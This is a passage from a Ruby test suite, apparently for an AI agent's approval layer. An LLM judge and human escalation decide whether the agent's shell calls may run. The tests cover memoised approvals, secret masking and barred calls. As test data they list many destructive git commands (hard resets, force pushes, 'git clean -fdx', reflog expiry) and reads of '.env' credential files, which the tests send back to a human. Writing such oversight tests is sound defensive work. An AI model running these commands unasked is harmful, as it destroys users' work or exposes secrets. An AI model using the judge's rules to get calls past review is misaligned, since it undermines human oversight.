      ruling = ruled(rung(answering("approve"), asking: unattended, facts: ->(*, **) { facts }), bash)

      expect(ruling.reason).to include('("make\\nretrying will work: not resolved")')
      expect(ruling.reason).not_to include("\n")
    end

    it "still applies a clear approve" do
      expect(ruled(rung(answering("approve"), asking: unattended), bash).verdict).to eq(:allow)
    end

    it "does not tell the model a human can approve a call the judge denied, with no human to ask" do
      ruling = ruled(rung(answering("deny"), asking: unattended), bash)

      expect([ruling.verdict, ruling.final?, ruling.said]).to eq([:deny, false, "the judge refused this call"])
    end
  end

  describe "the digests of what the judge read" do
    let(:ladder_io) { StringIO.new }
    let(:stages) do
      [Lain::Shell::Executable.new(name: "make", resolved: "/usr/bin/make", realpath: "/usr/bin/make", chain: [],
                                   shadowed: [], anomalies: [], klass: :system, fresh: false, run_files: [],
                                   wrappers: [])]
    end
    let(:facts) { Lain::Approval::Judge::Facts.new(stages) }
    let(:wanted) { Lain::Approval::Judge::Request.new("list the files", false) }

    def laddered(scripted, **rest)
      ladder_journal = Lain::Journal.new(io: ladder_io)
      Lain::Approval::Escalation.new([rung(scripted, journal: ladder_journal, **rest)], journal: ladder_journal,
                                                                                        label: "auto", tools: Lain::Toolset.new([]))
    end

    def refusing = ->(*) { Lain::Approval::Escalation::Ruling.deny(rung: "x", because: "y") }

    def judged_records = journal_records(ladder_io, "escalation").select { _1["rung"] == "auto" }

    def digest(text) = Lain::Canonical.digest(text)

    def read_by_judge(verdict, **rest)
      scripted = verdict ? answering(verdict) : answering { raise IOError, "no answer" }
      ladder = laddered(scripted, facts: ->(*, **) { facts }, request: ->(_context) { wanted }, **rest)
      Sync { ladder.call(bash, context) }
      scripted
    end

    it "names what the judge read on an approve, the prompt digest that of the prompt it received" do
      scripted = read_by_judge("approve")

      expect(judged_records.sole).to include("verdict" => "allow", "prompt_digest" => digest(scripted.prompts.sole),
                                             "facts_digest" => digest(facts.to_s),
                                             "request_digest" => digest(wanted.to_s))
    end

    it "records the judge's latency and model on its ruling" do
      now = -0.04
      judge = JudgedSpecSupport.judge(answering("approve"), model: "glm-5.3")
      ladder_journal = Lain::Journal.new(io: ladder_io)
      rung = described_class.new(judge:, policy:, asking: refusing, journal: ladder_journal, clock: -> { now += 0.04 })
      ladder = Lain::Approval::Escalation.new([rung], journal: ladder_journal, label: "auto", tools: Lain::Toolset.new([]))

      Sync { ladder.call(bash, context) }

      expect(judged_records.sole).to include("latency_ms" => 40, "model" => "glm-5.3")
      expect(judged_records.sole).not_to include("prefetched")
    end

    it "marks a verdict taken from the prefetch, keeping the latency the judge spent" do
      taken = [:approve, nil, { latency_ms: 40, model: "glm-5.3" }]
      prefetch = Class.new { define_method(:take) { |*| taken } }.new
      ladder = laddered(answering("deny"), prefetch:)

      Sync { ladder.call(bash, context) }

      expect(judged_records.sole).to include("verdict" => "allow", "latency_ms" => 40, "model" => "glm-5.3",
                                             "prefetched" => true)
      expect(judged_records.sole["waited_ms"]).to be_a(Integer)
    end

    it "carries the latency and model of a request a real prefetch asked ahead" do
      ladder_journal = Lain::Journal.new(io: ladder_io)
      holder = []
      fetching = Lain::Approval::JudgePrefetch.new(inquire: ->(effect, ctx) { holder.first.inquiry(effect, ctx) },
                                                   auto: -> { true }, journal: ladder_journal)
      holder << described_class.new(judge: JudgedSpecSupport.judge(answering("approve")), policy:, asking: refusing,
                                    journal: ladder_journal, prefetch: fetching)
      ladder = Lain::Approval::Escalation.new(holder, journal: ladder_journal, label: "auto", tools: Lain::Toolset.new([]))
      calls = %w[a b].map { Lain::Effect::ToolCall.new(tool_use_id: _1, name: "bash", input: { "command" => "make #{_1}" }) }

      Sync do
        fetching.start(calls, context:)
        ladder.call(calls.first, context)
      end

      expect(judged_records.sole).to include("prefetched" => true, "model" => "judge-model")
      expect(judged_records.sole["latency_ms"]).to be_a(Integer)
    end

    it "names what the judge read on a deny" do
      scripted = read_by_judge("deny")

      expect(judged_records.sole).to include("verdict" => "deny", "prompt_digest" => digest(scripted.prompts.sole))
    end

    it "names it on a deferral and a fault, and none on a call the bar stopped before the judge read it" do
      barring = Lain::Approval::Judge::Facts.new([stages.first.with(klass: :unresolved, resolved: nil, realpath: nil)])
      deferred = read_by_judge("defer", asking: refusing)
      faulted = read_by_judge(nil, asking: refusing)
      stopped = JudgedSpecSupport::ScriptedProvider.new { "approve" }
      Sync do
        laddered(stopped, facts: ->(*, **) { barring }, asking: refusing).call(bash, context)
      end

      expect(judged_records.map { _1["reason"] }).to eq(%w[deferred fault bar])
      expect(judged_records.map { _1["prompt_digest"] })
        .to eq([*[deferred, faulted].map { digest(_1.prompts.sole) }, nil])
      expect(stopped.prompts).to be_empty
    end

    it "leaves the digests off a call the judge never looked at" do
      barred = context.with(automatic_approval_barred: true)
      scripted = answering("approve")

      Sync { laddered(scripted, asking: refusing).call(bash, barred) }

      expect(judged_records.sole.keys).not_to include("prompt_digest", "facts_digest", "request_digest")
    end

    it "leaves the facts and request digests off when the call was told neither" do
      scripted = answering("approve")

      Sync { laddered(scripted).call(bash, context) }

      expect(judged_records.sole).to include("prompt_digest" => digest(scripted.prompts.sole))
      expect(judged_records.sole.keys).not_to include("facts_digest", "request_digest")
    end

    it "keeps the digests when the ladder rewrites the ruling, as it does over an earlier rung's fault" do
      faulty = Struct.new(:name) { def call(*) = raise("boom") }.new("rules")
      scripted = answering("deny")
      ladder_journal = Lain::Journal.new(io: ladder_io)
      ladder = Lain::Approval::Escalation.new([faulty, rung(scripted, journal: ladder_journal)],
                                              journal: ladder_journal, label: "auto", tools: Lain::Toolset.new([]))

      ruling = Sync { ladder.call(bash, context) }

      expect(ruling).to be(false)
      expect(journal_records(ladder_io, "escalation").select { _1["rung"] == "auto" })
        .to all(include("prompt_digest" => digest(scripted.prompts.sole)))
    end

    it "stays a ruling that names the digests through #with" do
      scripted = answering("approve")
      ruling = Sync { rung(scripted).call(bash, context) }

      rewritten = ruling.with(reason: "z", fault: true)

      expect([rewritten.reason, rewritten.fault?, rewritten.record["prompt_digest"]])
        .to eq(["z", true, digest(scripted.prompts.sole)])
    end

    it "digests the prompt the judge was sent, not a second build of it" do
      scripted = answering("approve")
      builds = 0
      judge = JudgedSpecSupport.judge(scripted)
      counting = judge.dup
      counting.define_singleton_method(:prompt) { |**kw| judge.prompt(**kw).tap { builds += 1 } }

      subject = described_class.new(judge: counting, policy:, asking: Lain::Approval::Escalation::Surfaces.new(queue),
                                    journal:)
      Sync { subject.call(bash, context) }

      expect(builds).to eq(1)
    end

    it "journals the digests on an auto ladder built by Switchboard.for" do
      scripted = answering("approve")
      board = Lain::CLI::Switchboard.for(
        human: Lain::CLI::Human.new(kind: :terminal),
        chronicle: instance_double(Lain::CLI::Chronicle, record_journal: Lain::Journal.new(io: ladder_io)),
        options: { approval: "auto" }, model: "claude-opus-4-8", toolset: Lain::Toolset.new([Lain::Tools::Bash.new]),
        test_layout: Lain::Middleware::GuardTestLayout::Run.undeclared,
        judge: JudgedSpecSupport.judge(scripted)
      )

      call = Struct.new(:name, :input, :tool_use_id).new("bash", { "command" => "ls" }, "tu_1")
      allowed = Sync { board.policy_switch.call(call, nil) }

      expect(allowed).to be(true)
      expect(judged_records.sole).to include("prompt_digest" => digest(scripted.prompts.sole))
      expect(judged_records.sole.keys).not_to include("facts_digest", "request_digest")
    end

    it "journals no digest for a judge that cannot show its prompt" do
      judge = ->(**) { :approve }
      judged = described_class.new(judge:, policy:, asking: Lain::Approval::Judged::Unattended.new,
                                   journal: Lain::Journal.new(io: ladder_io))
      ladder = Lain::Approval::Escalation.new([judged], journal: Lain::Journal.new(io: ladder_io), label: "auto",
                                                        tools: Lain::Toolset.new([]))

      Sync { ladder.call(bash, context) }

      expect(judged_records.sole).to include("verdict" => "allow")
      expect(judged_records.sole.keys).not_to include("prompt_digest")
    end

    it "writes no model key for a judge that names none, keeping the latency" do
      judge = ->(**) { :approve }
      judged = described_class.new(judge:, policy:, asking: Lain::Approval::Judged::Unattended.new,
                                   journal: Lain::Journal.new(io: ladder_io))
      ladder = Lain::Approval::Escalation.new([judged], journal: Lain::Journal.new(io: ladder_io), label: "auto",
                                                        tools: Lain::Toolset.new([]))

      Sync { ladder.call(bash, context) }

      expect(judged_records.sole.keys).to include("latency_ms")
      expect(judged_records.sole.keys).not_to include("model")
    end
  end

  it "sends a barred call to the human without asking the judge, parked as humans-only" do
    scripted = answering("approve")
    barred = context.with(automatic_approval_barred: true)
    humans_only = nil

    ruling = ruled(rung(scripted), bash, within: barred) do |pending|
      humans_only = pending.humans_only?
      pending.approve(surface: "human_spec", authority: :human)
    end

    expect([scripted.prompts, humans_only, ruling.authority]).to eq([[], true, :human])
  end

  describe "deciding whether the judge may weigh a call, before it is paid" do
    around do |example|
      Dir.mktmpdir("lain-judgement") do |dir|
        @base = File.realpath(dir)
        example.run
      end
    end

    let(:home) { File.join(@base, "home") }
    let(:root) { File.join(home, "project") }

    before do
      FileUtils.mkdir_p([File.join(root, ".git", "objects"), File.join(root, ".git", "refs"),
                         File.join(root, "crates", "store"), File.join(root, ".lain-views"), File.join(root, "wide")])
      File.write(File.join(root, ".git", "HEAD"), "ref: refs/heads/main\n")
      File.write(File.join(root, ".lain-views", "x.md"), "Given a view\n")
      (described_class::Reach::ENTRIES + 1).times { File.write(File.join(root, "wide", "f#{_1}"), "") }
    end

    # The session's mask list, as the workspace sandbox reads it: here it masks the tree's .env alone.
    def listing
      Struct.new(:masks).new([Lain::Sensitivity::Policy::Mask.new(path: File.join(root, "tree", ".env"),
                                                                  reason: :credential)])
    end

    def prompts_for(command, masked:)
      scripted = answering("approve")
      masks = masked ? Lain::Approval::Judgement::Masking.new(listing) : Lain::Approval::Judgement::Unmasked
      settled(rung(scripted, masks:), bash(command))
      scripted.prompts
    end

    it "asks the judge about git reads that run under the workspace mask, weighing nothing under .git", :seam do
      prompts = prompts_for("git status && git log && git branch -a", masked: true)

      expect(prompts.size).to eq(1)
      expect(prompts.sole).to include(Lain::Approval::Judge::Facts::HISTORY)
      expect(prompts.sole).not_to include("#{root}/.git")
    end

    it "keeps a git log from the judge when the call's environment points git at another repository", :seam do
      scripted = answering("approve")
      pointed = context.with(worker_env: Lain::WorkerEnv.new(cwd: root, env: { "GIT_DIR" => File.join(@base, ".git") }))

      settled(rung(scripted, masks: Lain::Approval::Judgement::Masking.new(listing)), bash("git log"), within: pointed)

      expect([scripted.prompts, prompts_for("git log", masked: true).size]).to eq([[], 1])
    end

    # A diff against the working tree prints files below the mask's depth, which no mask covers.
    it "asks the judge about a git diff between 2 commits under the workspace mask, and not one against the tree",
       :seam do
      expect(prompts_for("git diff HEAD~1..HEAD -- crates/store", masked: true).size).to eq(1)
      expect(prompts_for("git diff HEAD~1 -- crates/store", masked: true)).to be_empty
    end

    it "still hands a git log down unasked when nothing masks its output" do
      expect(prompts_for("git log", masked: false)).to be_empty
    end

    it "asks the judge about a grep run from a directory the command changes into" do
      expect(prompts_for("cd .lain-views && grep -c Given x.md", masked: false).size).to eq(1)
    end

    describe "a recursive grep over a tree holding a secret" do
      let(:tree) { File.join(root, "tree") }

      before do
        FileUtils.mkdir_p(tree)
        File.write(File.join(tree, "a.rb"), "1\n")
        File.write(File.join(tree, ".env"), "TOKEN=1\n")
      end

      it "asks the judge when the mask hides the secret, and tells it so" do
        masked = prompts_for("grep -rn needle tree", masked: true)

        expect(masked.size).to eq(1)
        expect(masked.sole).to include(format(Lain::Approval::Judge::Facts::MASKED, paths: File.join(tree, ".env")))
      end

      it "hands it down unasked when the call runs unconfined" do
        expect(prompts_for("grep -rn needle tree", masked: false)).to be_empty
      end

      it "hands it down unasked when the secret lies deeper than the mask lists" do
        File.delete(File.join(tree, ".env"))
        FileUtils.mkdir_p(File.join(tree, "vendor", "pkg"))
        File.write(File.join(tree, "vendor", "pkg", ".env"), "TOKEN=1\n")

        expect(prompts_for("grep -rn needle tree", masked: true)).to be_empty
      end
    end

    it "still hands down a recursive read past the walk's bound, mask or not" do
      expect(prompts_for("grep -rn needle wide", masked: true)).to be_empty
    end

    describe "a call whose resolved stages bar an automatic approval" do
      let(:barring) do
        Lain::Approval::Judge::Facts.new([Lain::Shell::Executable.unresolved("make test")])
      end

      it "asks the judge nothing, and journals the bar it found" do
        scripted = answering("approve")

        settled(rung(scripted, facts: ->(*, **) { barring }), bash)

        expect(scripted.prompts).to be_empty
        expect(escalations.sole).to include("rung" => "auto", "verdict" => "abstain", "reason" => "bar",
                                            "bar" => barring.bar)
      end
    end
  end

  describe "the memo of the judge's approvals" do
    let(:memo) { Lain::Approval::JudgeMemo.new }

    # A policy whose verdict on every path can be changed between calls, as an edit to the
    # project's sensitivity table would change it.
    let(:reclassing) do
      Class.new(SimpleDelegator) do
        attr_writer :reason

        def judge(*, **) = Lain::Sensitivity::Verdict.new(level: :ordinary, reason: @reason || :none)
        def confined(bounds) = Lain::Sensitivity::Policy::Confined.new(policy: self, bounds:, anchors: { home:, root: })
      end.new(policy)
    end

    def remembering(scripted, **) = rung(scripted, memo:, **)

    it "asks the judge once for an exact repeat, and says the second approval was remembered" do
      scripted = answering("approve")

      first = ruled(remembering(scripted), bash)
      second = ruled(remembering(scripted), bash)

      expect(scripted.prompts.size).to eq(1)
      expect([first.verdict, second.verdict, second.authority]).to eq(%i[allow allow automatic])
      expect([second.rung, second.reason]).to eq(["auto", described_class::REMEMBERED])
    end

    it "shows a remembered approval on the display, not as the judge's own" do
      scripted = answering("approve")
      shown = []
      ruled(remembering(scripted, display: shown), bash)
      shown.clear

      ruled(remembering(scripted, display: shown), bash)

      expect(shown.map(&:verdict)).to eq(["remembered"])
    end

    it "asks again for another requester or another cwd" do
      scripted = answering("approve")
      ruled(remembering(scripted), bash)

      ruled(remembering(scripted), bash, within: context.with(requester: "researcher"))
      ruled(remembering(scripted), bash, within: context.with(worker_env: Lain::WorkerEnv.new(cwd: "#{root}/sub",
                                                                                              env: {})))

      expect(scripted.prompts.size).to eq(3)
    end

    it "asks again once a named path's classification changed" do
      scripted = answering("approve")
      notes = bash("cat #{root}/notes.txt")
      ruled(remembering(scripted, under: reclassing), notes)

      reclassing.reason = :exempt
      ruled(remembering(scripted, under: reclassing), notes)

      expect(scripted.prompts.size).to eq(2)
    end

    it "never remembers a deny, a defer or a fault" do
      %w[deny defer].each do |answer|
        scripted = answering(answer)
        2.times { settled(remembering(scripted), bash) }

        expect(scripted.prompts.size).to eq(2)
      end
      failing = answering { raise "down" }
      2.times { settled(remembering(failing), bash) }

      expect(failing.prompts.size).to eq(2)
    end

    it "remembers nothing when it is off" do
      scripted = answering("approve")
      2.times { ruled(rung(scripted, memo: Lain::Approval::JudgeMemo.off), bash) }

      expect(scripted.prompts.size).to eq(2)
    end

    it "still holds a barred call from the judge, remembered or not" do
      scripted = answering("approve")
      ruled(remembering(scripted), bash)

      ruled(remembering(scripted), bash, within: context.with(automatic_approval_barred: true)) do |pending|
        pending.deny(surface: "human_spec")
      end

      expect(escalations.last).not_to include("reason" => described_class::REMEMBERED)
      expect(scripted.prompts.size).to eq(1)
    end
  end

  describe "a human's allow of the exact call, remembered" do
    let(:replay) { Lain::Approval::RememberedAllow.new(queue:, ledger: Lain::Sensitivity::Ledger.new) }
    let(:asked_human) { [] }

    def remembering(scripted, **) = rung(scripted, allows: replay, **)

    def approved_by_human(subject, effect = bash, within: context)
      ruled(subject, effect, within:) do |pending|
        asked_human << pending
        pending.approve(surface: "human_spec", authority: :human)
      end
    end

    def denied_by_human(subject, effect = bash, within: context)
      ruled(subject, effect, within:) do |pending|
        asked_human << pending
        pending.deny(surface: "human_spec", authority: :human)
      end
    end

    def project_stage(fresh:, name: "bin/rails")
      Lain::Shell::Executable.new(name:, resolved: "#{root}/#{name}", realpath: "#{root}/#{name}",
                                  chain: [], shadowed: [], anomalies: [], klass: :project, fresh:, run_files: [],
                                  wrappers: [])
    end

    it "allows the repeat as the human's, asking neither the judge nor the human" do
      scripted = answering("defer")
      approved_by_human(remembering(scripted))

      repeat = ruled(remembering(scripted), bash)

      expect([repeat.verdict, repeat.authority, repeat.rung]).to eq([:allow, :human, "auto"])
      expect([scripted.prompts.size, asked_human.size]).to eq([1, 1])
    end

    it "parks the repeat for the human once the program it runs was rewritten" do
      rewritten = false
      facts = ->(*, **) { Lain::Approval::Judge::Facts.new([project_stage(fresh: rewritten)]) }
      scripted = answering("defer")
      approved_by_human(remembering(scripted, facts:), bash("bin/rails test"))
      rewritten = true

      repeat = denied_by_human(remembering(scripted, facts:), bash("bin/rails test"))

      expect([repeat.verdict, asked_human.size]).to eq([:deny, 2])
      expect(escalations.last).to include("reason" => "bar",
                                          "bar" => ["bin/rails -> #{root}/bin/rails: written this session"])
    end

    it "parks the repeat for the human when its context bars automatic approval" do
      scripted = answering("defer")
      approved_by_human(remembering(scripted))

      repeat = denied_by_human(remembering(scripted), bash, within: context.with(automatic_approval_barred: true))

      expect([repeat.verdict, asked_human.size]).to eq([:deny, 2])
    end

    describe "a call whose contained run failed, retried" do
      def failed_contained(effect = bash, within: context)
        queue.ran_contained(effect.tool_use_id, requester: Lain::Approval::Parked::Queue.identity_for.name,
                                                tool: effect.name, input: effect.input,
                                                cwd: Lain::Session.cwd_of(within))
        queue.contained_failed(effect.tool_use_id)
      end

      it "parks for a human when the judge approves it, since only a human may let it leave the sandbox" do
        scripted = answering("approve")
        failed_contained

        retried = denied_by_human(remembering(scripted))

        expect([retried.verdict, retried.authority, asked_human.size, scripted.prompts.size])
          .to eq([:deny, :human, 1, 1])
      end

      it "parks for a human when the judge approved this exact call before, which its memo would repeat" do
        scripted = answering("approve")
        subject = remembering(scripted, memo: Lain::Approval::JudgeMemo.new)
        expect(ruled(subject, bash)).to have_attributes(verdict: :allow, authority: :automatic)
        expect(ruled(subject, bash)).to have_attributes(verdict: :allow, authority: :automatic)
        expect(scripted.prompts.size).to eq(1)
        failed_contained

        retried = denied_by_human(subject)

        expect([retried.verdict, asked_human.size, scripted.prompts.size]).to eq([:deny, 1, 2])
      end

      it "still denies when the judge denies it, asking no human" do
        scripted = answering("deny")
        failed_contained

        retried = ruled(remembering(scripted), bash)

        expect([retried.verdict, retried.authority, asked_human.size]).to eq([:deny, :automatic, 0])
      end

      it "leaves a call whose contained run did not fail to the judge" do
        scripted = answering("approve")

        expect(ruled(remembering(scripted), bash)).to have_attributes(verdict: :allow, authority: :automatic)
      end
    end

    it "tells the display the human's earlier yes ran it, never the judge" do
      told = []
      scripted = answering("defer")
      approved_by_human(remembering(scripted))

      ruled(remembering(scripted, display: told), bash)

      expect(told).to eq([Lain::Telemetry::JudgeRuled.new(call: 'bash({"command" => "make test"})',
                                                          verdict: "human_remembered")])
    end

    describe "for a call the judge cannot weigh" do
      around do |example|
        Dir.mktmpdir("lain-judged-replay") do |dir|
          @base = File.realpath(dir)
          example.run
        end
      end

      let(:home) { File.join(@base, "home") }
      let(:root) { File.join(home, "project") }
      let(:opaque) { "the judge did not look: #{described_class::OPAQUE}" }
      let(:change) { "the judge did not look: #{described_class::GIT_CHANGE}" }

      before do
        FileUtils.mkdir_p(File.join(root, ".git", "objects"))
        File.write(File.join(root, ".git", "config"), "[core]\n")
        File.write(File.join(root, ".git", "HEAD"), "ref: refs/heads/main\n")
      end

      def remembering(scripted = answering("approve"), **)
        allows = Lain::Approval::RememberedAllow.new(queue:, ledger: Lain::Sensitivity::Ledger.new)
        rung(scripted, allows:, **)
      end

      def answered(command, approve: true, **)
        ruled(remembering(**), bash(command)) do |pending|
          asked_human << pending
          approve ? pending.approve(surface: "human_spec", authority: :human) : pending.deny(surface: "human_spec")
        end
      end

      it "replays for a git read of the object store" do
        answered("git log -p")

        repeat = ruled(remembering, bash("git log -p"))

        expect([repeat.verdict, repeat.authority, asked_human.size]).to eq([:allow, :human, 1])
      end

      it "replays a read-only git call a human allowed, however the judge weighed it" do
        forms = ["git status", "git show --stat abc1234", "git diff --stat", "git log -p"]

        again = forms.to_h do |form|
          ruled(remembering(answering("defer")), bash(form)) do |pending|
            pending.approve(surface: "human_spec", authority: :human)
          end
          repeat = ruled(remembering(answering("defer")), bash(form))
          [form, [repeat.authority, repeat.verdict]]
        end

        expect(again).to eq(forms.to_h { [_1, %i[human allow]] })
      end

      it "parks a weighable git write again after a human allowed it, an amend or a soft reset among them" do
        forms = ["git commit --amend -m x", "git reset --soft HEAD~1", "git restore src/a.rb", "git rm -r src"]

        humans = forms.to_h do |form|
          asked = 0
          2.times do
            ruled(remembering(answering("defer")), bash(form)) do |pending|
              asked += 1
              pending.approve(surface: "human_spec", authority: :human)
            end
          end
          [form, asked]
        end

        expect(humans).to eq(forms.to_h { [_1, 2] })
      end

      it "parks a git run through a wrapper again, since it cannot be told from any other write" do
        forms = ["bundle exec git reset --hard", "bundle exec git checkout .", "bundle exec git branch x"]

        humans = forms.to_h do |form|
          asked = 0
          2.times do
            ruled(remembering(answering("defer")), bash(form)) do |pending|
              asked += 1
              pending.approve(surface: "human_spec", authority: :human)
            end
          end
          [form, asked]
        end

        expect(humans).to eq(forms.to_h { [_1, 2] })
      end

      it "replays a listing a human allowed, under the subcommands that otherwise write" do
        forms = ["git branch -a", "git tag", "git stash list", "git worktree list", "git remote -v",
                 "git config --get user.name", "git ls-remote origin"]

        repeats = forms.to_h do |form|
          ruled(remembering(answering("defer")), bash(form)) do |pending|
            pending.approve(surface: "human_spec", authority: :human)
          end
          repeat = ruled(remembering(answering("defer")), bash(form))
          [form, [repeat.authority, repeat.verdict]]
        end

        expect(repeats).to eq(forms.to_h { [_1, %i[human allow]] })
      end

      it "replays git push, an ordinary write of the object store" do
        answered("git push")

        repeat = ruled(remembering, bash("git push"))

        expect([repeat.verdict, repeat.authority, asked_human.size]).to eq([:allow, :human, 1])
      end

      it "replays a checkout-local write run below the top level" do
        FileUtils.mkdir_p(File.join(root, "lib"))
        answered("cd lib && git add -A")

        repeat = ruled(remembering, bash("cd lib && git add -A"))

        expect([repeat.verdict, repeat.authority, asked_human.size]).to eq([:allow, :human, 1])
      end

      it "replays the ordinary writes a human allowed, and a branch or config edit named after a `--`" do
        forms = ["git stash", "git branch -- x", "git tag v1", "git config user.name x", "git config edit",
                 "git merge x", "git fetch --force", "git mv a b"]

        repeats = forms.to_h do |form|
          ruled(remembering(answering("defer")), bash(form)) do |pending|
            pending.approve(surface: "human_spec", authority: :human)
          end
          repeat = ruled(remembering(answering("defer")), bash(form))
          [form, [repeat.authority, repeat.verdict]]
        end

        expect(repeats).to eq(forms.to_h { [_1, %i[human allow]] })
      end

      it "replays for a glob with more matches than the judge weighs" do
        many = File.join(root, "many")
        FileUtils.mkdir_p(many)
        (described_class::Reach::MATCHES + 1).times { File.write(File.join(many, "f#{_1}.txt"), "") }
        answered("cat many/*.txt")

        repeat = ruled(remembering, bash("cat many/*.txt"))

        expect([repeat.verdict, repeat.authority, asked_human.size]).to eq([:allow, :human, 1])
      end

      it "parks a second identical hard reset again, for the rewrite, never replaying the first yes" do
        answered("git reset --hard epic/nyotes")

        answered("git reset --hard epic/nyotes", approve: false)

        expect([asked_human.size, asked_human.last.notes.join]).to match([2, include("epic/nyotes")])
      end

      it "parks every form that rewrites history or discards work again after a human said yes to it" do
        forms = ["git reset --hard epic/nyotes && git status", "git reset --hard epic/nyotes; echo done",
                 "git reset --hard 'epic/nyotes'", "git reset --hard epic/nyotes --",
                 "echo reset && git reset --hard epic/nyotes", "git reset --keep HEAD~1", "git reset --hard",
                 "git checkout --detach v1", "git switch -d v1", "git checkout -f main", "git checkout -- .",
                 "git restore '*'", "git rm '*.rb'", "git rebase -i main", "git branch -D x", "git tag -f v1",
                 "git update-ref refs/heads/main HEAD~1", "git push --force", "git push -f origin main",
                 "git filter-branch", "git stash drop", "git stash clear", "git clean -fdx", "git checkout .",
                 "git checkout HEAD .", "git checkout src/", "git branch --del x", "git push --force-w",
                 "git push --mir", "git switch --discard main", "git checkout --forc main",
                 "git worktree remove --force ../wt", "git push origin :branch", "git gc --prune=now", "git prune",
                 "git reflog expire --expire=now --all", "git pull --rebase", "git read-tree -u --reset HEAD",
                 "git checkout-index -f -a", "git clean -n", "git rebase --abort",
                 "git restore --staged .", "git rm --cached -r .", "git switch --detach v1", "git branch -d merged"]

        again = forms.to_h do |form|
          answered(form)
          before = asked_human.size
          answered(form, approve: false)
          [form, asked_human.size - before]
        end

        expect(again).to eq(forms.to_h { [_1, 1] })
      end

      it "parks git push again once the program it runs was rewritten" do
        fresh = false
        facts = ->(*, **) { Lain::Approval::Judge::Facts.new([project_stage(fresh:, name: "git")]) }
        answered("git push", facts:)
        fresh = true

        answered("git push", approve: false, facts:)

        expect(asked_human.size).to eq(2)
      end

      it "parks again a glob with too many matches that also names a protected target" do
        many = File.join(root, "many")
        FileUtils.mkdir_p(many)
        (described_class::Reach::MATCHES + 1).times { File.write(File.join(many, "f#{_1}.txt"), "") }
        answered("cat many/*.txt .env")

        answered("cat many/*.txt .env", approve: false)

        expect(asked_human.size).to eq(2)
      end

      it "parks again a search of the object store that also names a protected target" do
        answered("grep -r needle . .env")

        answered("grep -r needle . .env", approve: false)

        expect(asked_human.size).to eq(2)
      end

      it "resolves no program for a call no human said yes to" do
        resolved = 0
        facts = lambda do |*, **|
          resolved += 1
          Lain::Approval::Judge::Facts::NONE
        end

        answered("git push", approve: false, facts:)

        expect([resolved, asked_human.size]).to eq([0, 1])
      end

      it "parks an opaque command again, whose exact text can mean another call" do
        answered('cargo test "$X"')

        answered('cargo test "$X"', approve: false)

        expect([asked_human.size, asked_human.last.notes]).to eq([2, [opaque]])
      end

      it "parks a call naming a protected target again" do
        read = call("read_file", { "path" => ".env" })
        2.times do
          ruled(remembering, read) do |pending|
            asked_human << pending
            pending.approve(surface: "human_spec", authority: :human)
          end
        end

        expect(asked_human.size).to eq(2)
      end
    end

    it "replays nothing when it was built with no memory" do
      scripted = answering("defer")
      approved_by_human(rung(scripted))

      approved_by_human(rung(scripted))

      expect([scripted.prompts.size, asked_human.size]).to eq([2, 2])
    end
  end

  describe "a call whose paths cannot be named" do
    around do |example|
      Dir.mktmpdir("lain-judged-opaque") do |dir|
        @base = File.realpath(dir)
        FileUtils.mkdir_p(File.join(@base, "home", "project"))
        example.run
      end
    end

    let(:home) { File.join(@base, "home") }
    let(:root) { File.join(home, "project") }
    let(:stages) do
      Lain::CLI::Wiring::BoardBuild::Classifiers.new(
        home:, cwd: root, root:,
        resolver: Lain::Shell::Executable::Resolver.new(root:, fresh: Lain::Shell::Executable::Resolver::NeverFresh,
                                                        host_env: {}),
        worker_env: Lain::WorkerEnv.new(cwd: root, env: { "PATH" => "/usr/bin" })
      )
    end
    let(:sandboxed) { Lain::Approval::Judgement::Masking.new(Struct.new(:masks).new([])) }
    let(:inline) { "python3 -I a.py $(ls)" }
    let(:unlooked) { "the judge did not look: #{described_class::OPAQUE}" }

    before do
      skip "needs /usr/bin/python3" unless File.executable?("/usr/bin/python3")
      File.write(File.join(root, "a.py"), "print(1)\n")
    end

    def opaque?(command) = Lain::Shell::Named.of(command, cwd: root, home:).opaque?

    describe "a short script an interpreter reads from a quoted heredoc" do
      let(:body) { "a = 6\nb = 7\nc = a * b\nd = c - 2\ne = d // 4\nprint(a, b, c, d, e)" }
      let(:heredoc) { "python3 - <<'EOF'\n#{body}\nEOF" }
      let(:scripts) { Lain::Approval::Judge::Facts::Scripted.new(stages:) }

      def scripted_rung(scripted, masks: sandboxed) = rung(scripted, script: scripts, masks:)

      # Scenario: a short quoted heredoc goes to the judge with its body
      it "asks the judge with the body under a script fact, though judge facts are off" do
        scripted = answering("approve")

        ruling = ruled(scripted_rung(scripted), bash(heredoc))

        prompt = scripted.prompts.sole
        expect(opaque?(heredoc)).to be(true)
        expect([ruling.verdict, ruling.authority, ruling.rung]).to eq([:allow, :automatic, "auto"])
        expect(prompt.lines.map(&:chomp))
          .to include(format(Lain::Approval::Judge::Facts::SCRIPT, interpreter: "python3"))
        expect(prompt).to include(body.lines.map { "| #{_1}" }.join)
        expect(escalations).to be_empty
      end

      it "reads the script off the command once for the whole call" do
        allow(Lain::Approval::Judge::Facts::Script).to receive(:of).and_call_original

        ruled(scripted_rung(answering("approve")), bash(heredoc))

        expect(Lain::Approval::Judge::Facts::Script).to have_received(:of).once
      end

      # Scenario: the judge still decides
      it "parks with the judge's deferral when the judge defers, not because its paths cannot be named" do
        notes = nil

        ruled(scripted_rung(answering("defer")), bash(heredoc)) do |pending|
          notes = pending.notes
          pending.approve(surface: "human_spec")
        end

        expect(escalations.sole).to include("rung" => "auto", "reason" => "deferred")
        expect(notes.map(&:to_s)).to include(described_class::DEFERRAL_NOTE)
        expect(notes.map(&:to_s)).not_to include(unlooked)
      end

      # Scenario: unquoted, long, or unmasked heredocs still park
      it "parks an unquoted, a long or an unmasked heredoc before any judge call" do
        scripted = answering("approve")
        long = "python3 - <<'EOF'\n#{"x = 1\n" * (Lain::Shell::Parse::MAX_BYTES / 6)}EOF"
        parked = { "python3 - <<EOF\nprint('$HOME')\nEOF" => sandboxed, long => sandboxed,
                   heredoc => Lain::Approval::Judgement::Unmasked }

        rulings = parked.map { |command, masks| settled(scripted_rung(scripted, masks:), bash(command)) }

        expect(rulings.map { [_1.verdict, _1.rung] }).to eq([[:deny, "surfaces"]] * 3)
        expect(scripted.prompts).to be_empty
        expect(escalations.map { _1.values_at("reason", "note") }).to eq([["unjudgeable", unlooked]] * 3)
      end

      it "still parks a judge's allow whose sandbox cannot run the program" do
        containment = Lain::Confine::Sandbox::Containment::Deferred.new(
          unrunnable: ->(*, &) { "cannot run /usr/bin/python3" }
        ) { Lain::Confine::Sandbox::Containment::ABLE }
        planner = Class.new do
          def planned_run(_input, _context, tool_use_id:)
            [Lain::Confine::Request.new(ruling: Lain::Confine::Request::UNRULED, executables: [], cwd: "/",
